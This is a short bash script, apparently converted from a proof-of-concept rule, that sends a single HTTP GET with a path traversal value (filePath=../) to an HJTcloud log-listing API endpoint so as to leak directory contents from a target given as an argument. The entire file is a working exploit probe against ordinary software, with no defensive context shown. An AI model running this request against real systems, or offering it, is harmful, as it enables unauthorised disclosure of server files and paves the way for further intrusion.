#!/bin/bash
# Converted from pocs\hjtcloud-directory-file-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/him/api/rest/V1.0/system/log/list?filePath=../"
